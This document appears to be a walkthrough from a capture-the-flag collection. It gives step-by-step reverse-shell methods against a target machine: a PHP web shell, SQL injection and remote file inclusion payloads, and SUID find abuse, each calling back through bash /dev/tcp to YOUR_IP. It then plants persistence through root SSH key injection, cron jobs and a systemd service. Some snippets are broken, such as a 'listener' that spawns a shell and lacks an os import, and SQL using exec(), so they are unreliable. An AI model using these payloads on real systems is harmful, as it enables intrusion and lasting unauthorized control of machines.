# Method 12: Reverse Shell (Advanced - 20-40 min)

## 🎯 Overview
Establish reverse shell connection for persistent access.

## 🔑 Prerequisites
- Network knowledge
- Reverse shell techniques
- Listener setup skills

## 🛠️ Steps

### Step 1: Listener Setup
```bash
# On attack machine
nc -lvnp 4444
# Or
python3 -c 'import socket; s=socket.socket(); s.bind(("0.0.0.0",4444)); s.listen(1); (conn,addr)=s.accept(); os.dup2(conn.fileno(),0); os.dup2(conn.fileno(),1); os.dup2(conn.fileno(),2); os.execl("/bin/bash",["bash","-i"],None)'
```

### Step 2: Reverse Shell Vectors

#### Method A: Web Shell Upload
```bash
# Upload PHP reverse shell
echo '<?php exec("/bin/bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\""); ?>' > shell.php

# Upload via web interface
curl -F "file=@shell.php" http://<IP>/upload.php

# Execute shell
curl http://<IP>/uploads/shell.php
```

#### Method B: SQL Injection Shell
```bash
# SQL injection for reverse shell
curl -X POST http://<IP>/portal/ \
  -d "username=admin'; exec('/bin/bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\"'); --&password=anything"
```

#### Method C: File Inclusion Shell
```bash
# Include reverse shell file
curl "http://<IP>/portal/index.php?file=http://YOUR_IP/shell.php"
```

#### Method D: SUID Binary Abuse
```bash
# Use SUID binary for reverse shell
/home/nexus/bin/find /etc/passwd -exec 'bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\"' \;
```

### Step 3: Persistent Access

#### Method A: SSH Key Injection
```bash
# Generate SSH key on compromised machine
ssh-keygen -t rsa -b 2048 -f /tmp/id_rsa -N ""

# Add to authorized_keys
mkdir -p /root/.ssh
chmod 700 /root/.ssh
echo "ssh-rsa AAAAB3NzaC1yc2E..." >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# Connect with key
ssh -i /tmp/id_rsa root@<IP>
```

#### Method B: Cron Job Persistence
```bash
# Add reverse shell to cron
echo "*/5 * * * * /bin/bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\"" >> /etc/cron.d/persistence
```

#### Method C: Systemd Service
```bash
# Create systemd service
cat > /etc/systemd/system/persistence.service << 'EOF'
[Unit]
Description=Persistence

[Service]
Type=simple
ExecStart=/bin/bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"

[Install]
WantedBy=multi-user.target
EOF

systemctl enable persistence
systemctl start persistence
```

### Step 4: Post-Exploitation
```bash
# Stabilize shell
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Upgrade to TTY
script /dev/null -c /bin/bash

# Capture flags
cat /home/nexus/user.txt
cat /root/root.txt
```

## 📊 Success Rate
- **Difficulty**: Advanced
- **Success Rate**: 50%
- **Time Required**: 20-40 minutes

## 💡 Tips
- Use multiple reverse shell methods
- Ensure listener is active before exploitation
- Stabilize shell for better control
- Use SSH keys for persistent access

## ⚠️ Notes
- Requires network connectivity from target
- May be blocked by firewalls
- Reverse shells can be unstable
- Combine with other methods for better success
